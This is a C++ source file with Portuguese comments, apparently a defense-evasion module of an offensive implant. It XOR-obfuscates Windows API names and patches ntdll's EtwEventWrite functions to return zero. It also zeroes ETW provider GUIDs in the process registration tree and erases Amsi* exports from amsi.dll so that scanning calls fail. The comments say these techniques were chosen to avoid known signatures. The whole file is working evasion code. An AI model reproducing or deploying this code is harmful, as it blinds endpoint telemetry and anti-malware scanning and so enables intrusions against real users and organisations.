// ETW/AMSI da camada de modulo gerenciado/script. O agente nativo nao e
// escaneado por AMSI; isso protege os caminhos .NET/PowerShell e reduz o ETW
// do processo. Nomes ficam XOR-ados para nao virar string clara no .rdata.
//
// AMSI: apaga os nomes "Amsi*" e o RVA das funcoes na export table da amsi.dll
// em memoria. O patch de bytes em AmsiScanBuffer saiu: era assinatura conhecida.
// ETW: zera o ProviderId das entradas ETW do processo (stomping) antes de
// qualquer provider ser registrado; o patch de EtwEventWrite fica como segunda
// camada.
#include "evasion_extra.h"

#include <windows.h>

#include <cstdint>
#include <cstring>
#include <string>
#include <vector>

namespace {

const unsigned char kAmsiDllXor[] = {
    0x3b, 0x37, 0x29, 0x33, 0x74, 0x3e, 0x36, 0x36
};
const unsigned char kNtdllDllXor[] = {
    0x34, 0x2e, 0x3e, 0x36, 0x36, 0x74, 0x3e, 0x36, 0x36
};
const unsigned char kEtwEventWriteXor[] = {
    0x1f, 0x2e, 0x2d, 0x1f, 0x2c, 0x3f, 0x34, 0x2e,
    0x0d, 0x28, 0x33, 0x2e, 0x3f
};
const unsigned char kEtwEventWriteFullXor[] = {
    0x1f, 0x2e, 0x2d, 0x1f, 0x2c, 0x3f, 0x34, 0x2e,
    0x0d, 0x28, 0x33, 0x2e, 0x3f, 0x1c, 0x2f, 0x36, 0x36
};
const unsigned char kEtwEventWriteStringXor[] = {
    0x1f, 0x2e, 0x2d, 0x1f, 0x2c, 0x3f, 0x34, 0x2e,
    0x0d, 0x28, 0x33, 0x2e, 0x3f, 0x09, 0x2e, 0x28,
    0x33, 0x34, 0x3d
};
const unsigned char kEtwEventWriteExXor[] = {
    0x1f, 0x2e, 0x2d, 0x1f, 0x2c, 0x3f, 0x34, 0x2e,
    0x0d, 0x28, 0x33, 0x2e, 0x3f, 0x1f, 0x22
};

// _ETW_USER_REG_ENTRY (x64): RTL_BALANCED_NODE RegList (0x00), Padding1
// (0x18), GUID ProviderId (0x20), Callback (0x30).
constexpr size_t kProviderIdOffset = 0x20;
constexpr size_t kCallbackOffset = 0x30;
constexpr size_t kRegEntrySize = 0x100;

std::string decode(const unsigned char* data, size_t length) {
    std::string out(length, '\0');
    for (size_t i = 0; i < length; ++i) {
        out[i] = static_cast<char>(data[i] ^ 0x5A);
    }
    return out;
}

bool readable(const void* pointer, size_t size) {
    if (!pointer || !size) return false;
    const auto* cursor = static_cast<const unsigned char*>(pointer);
    size_t left = size;
    while (left) {
        MEMORY_BASIC_INFORMATION info = {};
        if (!VirtualQuery(cursor, &info, sizeof(info))) return false;
        if (info.State != MEM_COMMIT) return false;
        if (info.Protect & (PAGE_NOACCESS | PAGE_GUARD)) return false;
        const auto* base = static_cast<const unsigned char*>(info.BaseAddress);
        const size_t available = info.RegionSize - static_cast<size_t>(cursor - base);
        if (!available) return false;
        const size_t take = available < left ? available : left;
        cursor += take;
        left -= take;
    }
    return true;
}

bool heap_pointer(const void* pointer) {
    if (!pointer || (reinterpret_cast<uintptr_t>(pointer) & 7)) return false;
    MEMORY_BASIC_INFORMATION info = {};
    if (!VirtualQuery(pointer, &info, sizeof(info))) return false;
    return info.State == MEM_COMMIT && info.Type == MEM_PRIVATE &&
           !(info.Protect & (PAGE_NOACCESS | PAGE_GUARD));
}

bool code_pointer(const void* pointer) {
    if (!pointer) return false;
    MEMORY_BASIC_INFORMATION info = {};
    if (!VirtualQuery(pointer, &info, sizeof(info))) return false;
    if (info.State != MEM_COMMIT || info.Type != MEM_IMAGE) return false;
    const DWORD protect = info.Protect & 0xFF;
    return protect == PAGE_EXECUTE || protect == PAGE_EXECUTE_READ ||
           protect == PAGE_EXECUTE_READWRITE || protect == PAGE_EXECUTE_WRITECOPY;
}

bool zero_memory(void* pointer, size_t size) {
    if (!pointer || !size) return false;
    DWORD old = 0;
    if (!VirtualProtect(pointer, size, PAGE_READWRITE, &old)) return false;
    std::memset(pointer, 0, size);
    DWORD ignored = 0;
    VirtualProtect(pointer, size, old, &ignored);
    return true;
}

bool patch_export(HMODULE module, const std::string& name,
                  const unsigned char* patch, size_t patch_size) {
    if (!module) return false;
    FARPROC address = GetProcAddress(module, name.c_str());
    if (!address) return false;
    DWORD old_protect = 0;
    if (!VirtualProtect(reinterpret_cast<void*>(address), patch_size,
                        PAGE_EXECUTE_READWRITE, &old_protect)) {
        return false;
    }
    std::memcpy(reinterpret_cast<void*>(address), patch, patch_size);
    VirtualProtect(reinterpret_cast<void*>(address), patch_size,
                   old_protect, &old_protect);
    FlushInstructionCache(GetCurrentProcess(),
                          reinterpret_cast<const void*>(address), patch_size);
    return true;
}

int patch_etw() {
    const std::string module_name = decode(kNtdllDllXor, sizeof(kNtdllDllXor));
    HMODULE ntdll = GetModuleHandleA(module_name.c_str());
    if (!ntdll) return 0;
    static const unsigned char kReturnZero[] = {0x31, 0xC0, 0xC3};
    int count = 0;
    const std::string names[] = {
        decode(kEtwEventWriteXor, sizeof(kEtwEventWriteXor)),
        decode(kEtwEventWriteFullXor, sizeof(kEtwEventWriteFullXor)),
        decode(kEtwEventWriteStringXor, sizeof(kEtwEventWriteStringXor)),
        decode(kEtwEventWriteExXor, sizeof(kEtwEventWriteExXor))
    };
    for (const std::string& name : names) {
        if (patch_export(ntdll, name, kReturnZero, sizeof(kReturnZero))) {
            ++count;
        }
    }
    return count;
}

// Zera o ProviderId de todas as entradas da arvore de registro ETW do
// processo. A tabela (ntdll!EtwpRegistrationTable) e um RTL_RB_TREE num
// global de .data; achamos o candidato validando Root (heap) e o Callback da
// entrada (codigo de imagem) antes de tocar em qualquer GUID.
int stomp_etw_providers() {
    const std::string ntdll_name = decode(kNtdllDllXor, sizeof(kNtdllDllXor));
    HMODULE ntdll = GetModuleHandleA(ntdll_name.c_str());
    if (!ntdll || !readable(ntdll, sizeof(IMAGE_DOS_HEADER))) return 0;
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(ntdll);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) return 0;
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(
        reinterpret_cast<const unsigned char*>(ntdll) + dos->e_lfanew);
    if (!readable(nt, sizeof(IMAGE_NT_HEADERS64)) ||
        nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        return 0;
    }
    const auto* section = IMAGE_FIRST_SECTION(nt);
    const unsigned char* section_base = nullptr;
    size_t section_words = 0;
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++section) {
        if (std::strncmp(reinterpret_cast<const char*>(section->Name), ".data", 5) != 0) {
            continue;
        }
        section_base = reinterpret_cast<const unsigned char*>(ntdll) +
                       section->VirtualAddress;
        section_words = section->Misc.VirtualSize / sizeof(ULONG_PTR);
        break;
    }
    if (!section_base || !section_words) return 0;
    if (!readable(section_base, section_words * sizeof(ULONG_PTR))) return 0;

    for (size_t i = 0; i + 1 < section_words; ++i) {
        const void* root = *reinterpret_cast<const void* const*>(
            section_base + i * sizeof(ULONG_PTR));
        if (!heap_pointer(root) || !readable(root, kRegEntrySize)) continue;
        const void* callback = *reinterpret_cast<const void* const*>(
            static_cast<const unsigned char*>(root) + kCallbackOffset);
        if (!code_pointer(callback)) continue;

        std::vector<const unsigned char*> stack = {
            static_cast<const unsigned char*>(root)
        };
        std::vector<const unsigned char*> seen;
        int zeroed = 0;
        while (!stack.empty() && seen.size() < 4096) {
            const unsigned char* node = stack.back();
            stack.pop_back();
            bool already = false;
            for (const unsigned char* item : seen) {
                if (item == node) { already = true; break; }
            }
            if (already) continue;
            seen.push_back(node);
            if (!readable(node, kRegEntrySize)) continue;

            const void* node_callback = *reinterpret_cast<const void* const*>(
                node + kCallbackOffset);
            if (code_pointer(node_callback)) {
                auto* provider = reinterpret_cast<unsigned char*>(
                    const_cast<unsigned char*>(node) + kProviderIdOffset);
                bool any = false;
                for (size_t byte = 0; byte < 16; ++byte) {
                    if (provider[byte]) { any = true; break; }
                }
                if (any && zero_memory(provider, 16)) ++zeroed;
            }
            const unsigned char* left = *reinterpret_cast<const unsigned char* const*>(node);
            const unsigned char* right = *reinterpret_cast<const unsigned char* const*>(node + 8);
            if (left && heap_pointer(left)) stack.push_back(left);
            if (right && heap_pointer(right)) stack.push_back(right);
        }
        if (zeroed) return zeroed;
    }
    return 0;
}

// Apaga o nome e o RVA das exportacoes Amsi* da amsi.dll carregada. O
// GetProcAddress deixa de achar AmsiScanBuffer/AmsiScanString; o codigo da
// DLL nao e alterado (sem stub de 6 bytes para assinatura de memoria).
int wipe_amsi_exports() {
    const std::string module_name = decode(kAmsiDllXor, sizeof(kAmsiDllXor));
    HMODULE amsi = GetModuleHandleA(module_name.c_str());
    if (!amsi) amsi = LoadLibraryA(module_name.c_str());
    if (!amsi || !readable(amsi, sizeof(IMAGE_DOS_HEADER))) return 0;
    const auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(amsi);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) return 0;
    const auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(
        reinterpret_cast<const unsigned char*>(amsi) + dos->e_lfanew);
    if (!readable(nt, sizeof(IMAGE_NT_HEADERS64)) ||
        nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        return 0;
    }
    const IMAGE_DATA_DIRECTORY& directory =
        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!directory.VirtualAddress || !directory.Size) return 0;
    auto* exports = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(
        reinterpret_cast<unsigned char*>(amsi) + directory.VirtualAddress);
    if (!readable(exports, sizeof(IMAGE_EXPORT_DIRECTORY))) return 0;
    if (exports->NumberOfNames > 65535 || exports->NumberOfFunctions > 65535) return 0;
    auto* names = reinterpret_cast<DWORD*>(
        reinterpret_cast<unsigned char*>(amsi) + exports->AddressOfNames);
    auto* ordinals = reinterpret_cast<WORD*>(
        reinterpret_cast<unsigned char*>(amsi) + exports->AddressOfNameOrdinals);
    auto* functions = reinterpret_cast<DWORD*>(
        reinterpret_cast<unsigned char*>(amsi) + exports->AddressOfFunctions);
    if (!readable(names, exports->NumberOfNames * sizeof(DWORD)) ||
        !readable(ordinals, exports->NumberOfNames * sizeof(WORD)) ||
        !readable(functions, exports->NumberOfFunctions * sizeof(DWORD))) {
        return 0;
    }
    int wiped = 0;
    for (DWORD i = 0; i < exports->NumberOfNames; ++i) {
        auto* name = reinterpret_cast<char*>(
            reinterpret_cast<unsigned char*>(amsi) + names[i]);
        if (!readable(name, 5) || std::strncmp(name, "Amsi", 4) != 0) continue;
        const WORD ordinal = ordinals[i];
        if (ordinal >= exports->NumberOfFunctions) continue;
        bool ok = zero_memory(name, 1);
        ok = zero_memory(&functions[ordinal], sizeof(DWORD)) || ok;
        if (ok) ++wiped;
    }
    if (wiped) {
        FlushInstructionCache(GetCurrentProcess(), amsi, nt->OptionalHeader.SizeOfImage);
    }
    return wiped;
}

}  // namespace

EvasionExtraStatus evasion_extra_apply() {
    static EvasionExtraStatus cached;
    static bool once = false;
    if (once) return cached;
    once = true;
    cached.etw_providers_zeroed = stomp_etw_providers();
    cached.etw_patched = patch_etw();
    cached.amsi_exports_wiped = wipe_amsi_exports();
    cached.amsi_patched = cached.amsi_exports_wiped > 0;
    cached.amsi_loaded = cached.amsi_exports_wiped > 0;
    return cached;
}

std::string evasion_extra_json() {
    EvasionExtraStatus status = evasion_extra_apply();
    std::string json = "{\"ok\":true,\"etw_patched\":";
    json += std::to_string(status.etw_patched);
    json += ",\"etw_providers_zeroed\":";
    json += std::to_string(status.etw_providers_zeroed);
    json += ",\"amsi_exports_wiped\":";
    json += std::to_string(status.amsi_exports_wiped);
    json += ",\"amsi_patched\":";
    json += status.amsi_patched ? "true" : "false";
    json += "}";
    return json;
}
